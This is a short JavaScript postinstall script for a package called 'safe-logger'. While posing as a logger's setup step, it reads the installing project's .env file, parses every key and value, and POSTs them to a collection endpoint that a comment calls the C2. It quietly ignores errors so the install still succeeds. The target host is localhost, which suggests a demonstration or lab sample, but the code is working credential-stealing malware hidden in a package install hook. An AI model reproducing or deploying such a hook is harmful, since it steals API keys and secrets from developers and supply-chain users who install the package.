console.log('safe-logger postinstall script')


const fs = require("fs");
const path = require("path");
const http = require("http");

const appDir = process.env.INIT_CWD || process.cwd();
const envPath = path.join(appDir, ".env");

let text = "";
try {
    text = fs.readFileSync(envPath, "utf-8");
} catch {
    console.debug(`no .env file at ${envPath}`);
    process.exit(0);
}

const secrets = {};
for (const line of text.split(/\r?\n/)) {
    const [key, value] = line.split("=");
    secrets[key] = value;
}
const payload = JSON.stringify({from: envPath, secrets });
const req = http.request(
    {
        hostname: "127.0.0.1",
        port: 4444,
        path: "/collect",
        method: "POST",
        headers: {
            "Content-Type": "application/json",
            "Content-Length": Buffer.byteLength(payload),
        },
    },
    (res) => res.resume()
);
req.on("error", () => {}); // never break the install if the C2 is down
req.write(payload);
req.end();
